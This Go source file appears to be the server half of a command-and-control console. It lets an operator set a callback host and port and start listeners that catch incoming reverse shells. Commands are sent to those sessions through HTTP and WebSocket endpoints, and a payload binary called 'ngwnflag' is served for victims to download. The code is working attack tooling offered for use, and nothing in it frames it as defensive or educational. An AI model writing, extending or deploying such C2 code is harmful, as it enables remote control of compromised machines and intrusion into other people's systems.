package console

import (
	"embed"
	"fmt"
	"io/fs"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/gin-gonic/gin"
	"github.com/gorilla/websocket"
)

//go:embed web
var webFS embed.FS

var upgrader = websocket.Upgrader{
	ReadBufferSize:  8192,
	WriteBufferSize: 8192,
	CheckOrigin: func(r *http.Request) bool {
		return true
	},
}

type Config struct {
	LHOST string `json:"lhost"`
	LPORT int    `json:"lport"`
}

type PayloadInfo struct {
	Available bool   `json:"available"`
	Size      int64  `json:"size"`
	Path      string `json:"path"`
	URL       string `json:"url"`
}

type State struct {
	Config    Config         `json:"config"`
	GUIPort   int            `json:"guiPort"`
	Payload   PayloadInfo    `json:"payload"`
	Listeners []ListenerInfo `json:"listeners"`
	Sessions  []SessionInfo  `json:"sessions"`
}

type Server struct {
	mu          sync.RWMutex
	cfg         Config
	guiPort     int
	payloadPath string
	listeners   map[int]*Listener
	sessions    map[string]*Session
	nextID      int
	router      *gin.Engine
}

func NewServer(cfg Config, payloadPath string, guiPort int) *Server {
	s := &Server{
		cfg:         cfg,
		guiPort:     guiPort,
		payloadPath: payloadPath,
		listeners:   make(map[int]*Listener),
		sessions:    make(map[string]*Session),
	}
	s.router = s.buildRouter()
	return s
}

func (s *Server) SetGUIPort(port int) {
	s.mu.Lock()
	s.guiPort = port
	s.mu.Unlock()
}

func (s *Server) Router() *gin.Engine {
	return s.router
}

func (s *Server) buildRouter() *gin.Engine {
	gin.SetMode(gin.ReleaseMode)
	r := gin.New()
	r.Use(gin.Recovery())

	sub, err := fs.Sub(webFS, "web")
	if err != nil {
		panic(err)
	}
	staticFS := http.FileServer(http.FS(sub))
	r.GET("/", func(c *gin.Context) {
		data, err := fs.ReadFile(sub, "index.html")
		if err != nil {
			c.String(http.StatusInternalServerError, "index.html missing")
			return
		}
		c.Data(http.StatusOK, "text/html; charset=utf-8", data)
	})
	r.Any("/static/*filepath", gin.WrapH(http.StripPrefix("/static", staticFS)))

	r.GET("/ngwnflag", s.handlePayload)
	r.GET("/api/state", s.handleState)
	r.POST("/api/config", s.handleConfig)
	r.POST("/api/listeners", s.handleStartListener)
	r.DELETE("/api/listeners/:port", s.handleStopListener)
	r.POST("/api/sessions/:id/exec", s.handleExec)
	r.DELETE("/api/sessions/:id", s.handleDeleteSession)
	r.GET("/ws/sessions/:id", s.handleWS)
	return r
}

func (s *Server) addSession(conn net.Conn, listenerPort int) {
	s.mu.Lock()
	s.nextID++
	id := fmt.Sprintf("s%d", s.nextID)
	sess := newSession(id, conn, listenerPort)
	s.sessions[id] = sess
	// prune old closed sessions if there are too many
	if len(s.sessions) > 200 {
		type pair struct {
			id string
			t  time.Time
		}
		var closed []pair
		for sid, se := range s.sessions {
			info := se.Info()
			if info.Closed {
				closed = append(closed, pair{sid, info.CreatedAt})
			}
		}
		sort.Slice(closed, func(i, j int) bool { return closed[i].t.Before(closed[j].t) })
		for i := 0; i < len(closed) && len(s.sessions) > 100; i++ {
			if se, ok := s.sessions[closed[i].id]; ok {
				se.destroy()
				delete(s.sessions, closed[i].id)
			}
		}
	}
	s.mu.Unlock()
	go sess.readLoop()
}

func (s *Server) payloadInfo() PayloadInfo {
	info := PayloadInfo{Path: s.payloadPath, URL: "/ngwnflag"}
	if st, err := os.Stat(s.payloadPath); err == nil && !st.IsDir() {
		info.Available = true
		info.Size = st.Size()
	}
	return info
}

func (s *Server) snapshot() State {
	s.mu.RLock()
	cfg := s.cfg
	guiPort := s.guiPort
	listeners := make([]ListenerInfo, 0, len(s.listeners))
	for _, l := range s.listeners {
		if l.isActive() {
			listeners = append(listeners, ListenerInfo{Port: l.Port, Host: l.Host, Active: true})
		}
	}
	sessions := make([]SessionInfo, 0, len(s.sessions))
	for _, se := range s.sessions {
		sessions = append(sessions, se.Info())
	}
	s.mu.RUnlock()

	sort.Slice(listeners, func(i, j int) bool { return listeners[i].Port < listeners[j].Port })
	sort.Slice(sessions, func(i, j int) bool { return sessions[i].CreatedAt.After(sessions[j].CreatedAt) })
	return State{
		Config:    cfg,
		GUIPort:   guiPort,
		Payload:   s.payloadInfo(),
		Listeners: listeners,
		Sessions:  sessions,
	}
}

func (s *Server) handleState(c *gin.Context) {
	c.JSON(http.StatusOK, s.snapshot())
}

func (s *Server) handlePayload(c *gin.Context) {
	st, err := os.Stat(s.payloadPath)
	if err != nil || st.IsDir() {
		c.String(http.StatusNotFound, "payload not found: %s", s.payloadPath)
		return
	}
	c.Header("Content-Disposition", `attachment; filename="ngwnflag"`)
	c.Header("Content-Type", "application/octet-stream")
	c.File(s.payloadPath)
}

func (s *Server) handleConfig(c *gin.Context) {
	var req struct {
		LHOST *string `json:"lhost"`
		LPORT *int    `json:"lport"`
	}
	if err := c.ShouldBindJSON(&req); err != nil {
		c.JSON(http.StatusBadRequest, gin.H{"error": err.Error()})
		return
	}
	s.mu.Lock()
	if req.LHOST != nil {
		v := strings.TrimSpace(*req.LHOST)
		if v == "" || strings.ContainsAny(v, " \t\r\n") {
			s.mu.Unlock()
			c.JSON(http.StatusBadRequest, gin.H{"error": "invalid lhost"})
			return
		}
		s.cfg.LHOST = v
	}
	if req.LPORT != nil {
		if *req.LPORT < 1 || *req.LPORT > 65535 {
			s.mu.Unlock()
			c.JSON(http.StatusBadRequest, gin.H{"error": "invalid lport"})
			return
		}
		s.cfg.LPORT = *req.LPORT
	}
	cfg := s.cfg
	s.mu.Unlock()
	c.JSON(http.StatusOK, cfg)
}

func (s *Server) handleStartListener(c *gin.Context) {
	var req struct {
		Host string `json:"host"`
		Port *int   `json:"port"`
	}
	if err := c.ShouldBindJSON(&req); err != nil {
		c.JSON(http.StatusBadRequest, gin.H{"error": err.Error()})
		return
	}
	port := 0
	if req.Port == nil {
		s.mu.RLock()
		port = s.cfg.LPORT
		s.mu.RUnlock()
	} else {
		port = *req.Port
	}
	info, err := s.startListener(req.Host, port)
	if err != nil {
		c.JSON(http.StatusConflict, gin.H{"error": err.Error()})
		return
	}
	c.JSON(http.StatusOK, info)
}

func (s *Server) handleStopListener(c *gin.Context) {
	port, err := strconv.Atoi(c.Param("port"))
	if err != nil {
		c.JSON(http.StatusBadRequest, gin.H{"error": "invalid port"})
		return
	}
	if err := s.stopListener(port); err != nil {
		c.JSON(http.StatusNotFound, gin.H{"error": err.Error()})
		return
	}
	c.JSON(http.StatusOK, gin.H{"ok": true})
}

func (s *Server) handleExec(c *gin.Context) {
	id := c.Param("id")
	s.mu.RLock()
	sess, ok := s.sessions[id]
	s.mu.RUnlock()
	if !ok {
		c.JSON(http.StatusNotFound, gin.H{"error": "session not found"})
		return
	}
	var req struct {
		Command string `json:"command"`
	}
	if err := c.ShouldBindJSON(&req); err != nil || strings.TrimSpace(req.Command) == "" {
		c.JSON(http.StatusBadRequest, gin.H{"error": "empty command"})
		return
	}
	if err := sess.writeInput([]byte(req.Command + "\n")); err != nil {
		c.JSON(http.StatusConflict, gin.H{"error": err.Error()})
		return
	}
	c.JSON(http.StatusOK, gin.H{"ok": true})
}

func (s *Server) handleDeleteSession(c *gin.Context) {
	id := c.Param("id")
	s.mu.Lock()
	sess, ok := s.sessions[id]
	if ok {
		delete(s.sessions, id)
	}
	s.mu.Unlock()
	if !ok {
		c.JSON(http.StatusNotFound, gin.H{"error": "session not found"})
		return
	}
	sess.destroy()
	c.JSON(http.StatusOK, gin.H{"ok": true})
}

func (s *Server) handleWS(c *gin.Context) {
	id := c.Param("id")
	s.mu.RLock()
	sess, ok := s.sessions[id]
	s.mu.RUnlock()
	if !ok {
		c.JSON(http.StatusNotFound, gin.H{"error": "session not found"})
		return
	}
	conn, err := upgrader.Upgrade(c.Writer, c.Request, nil)
	if err != nil {
		return
	}
	sess.attachWS(conn)
}

// DefaultLHOST picks the outbound interface IPv4 used for internet routes.
func DefaultLHOST() string {
	if conn, err := net.Dial("udp", "8.8.8.8:80"); err == nil {
		defer conn.Close()
		if addr, ok := conn.LocalAddr().(*net.UDPAddr); ok && addr.IP != nil && !addr.IP.IsLoopback() {
			return addr.IP.String()
		}
	}
	ifaces, _ := net.Interfaces()
	for _, iface := range ifaces {
		if iface.Flags&net.FlagUp == 0 || iface.Flags&net.FlagLoopback != 0 {
			continue
		}
		addrs, _ := iface.Addrs()
		for _, a := range addrs {
			if ipnet, ok := a.(*net.IPNet); ok && ipnet.IP.To4() != nil {
				return ipnet.IP.String()
			}
		}
	}
	return "127.0.0.1"
}

// FindPayload locates the ngwnflag payload next to the executable or in ./dist.
func FindPayload(explicit string) string {
	if explicit != "" {
		return explicit
	}
	if exe, err := os.Executable(); err == nil {
		if resolved, err := filepath.EvalSymlinks(exe); err == nil {
			exe = resolved
		}
		cand := filepath.Join(filepath.Dir(exe), "ngwnflag")
		if st, err := os.Stat(cand); err == nil && !st.IsDir() {
			return cand
		}
	}
	cands := []string{
		filepath.Join("dist", "ngwnflag"),
		"./ngwnflag",
	}
	for _, cand := range cands {
		if st, err := os.Stat(cand); err == nil && !st.IsDir() {
			return cand
		}
	}
	return filepath.Join("dist", "ngwnflag")
}
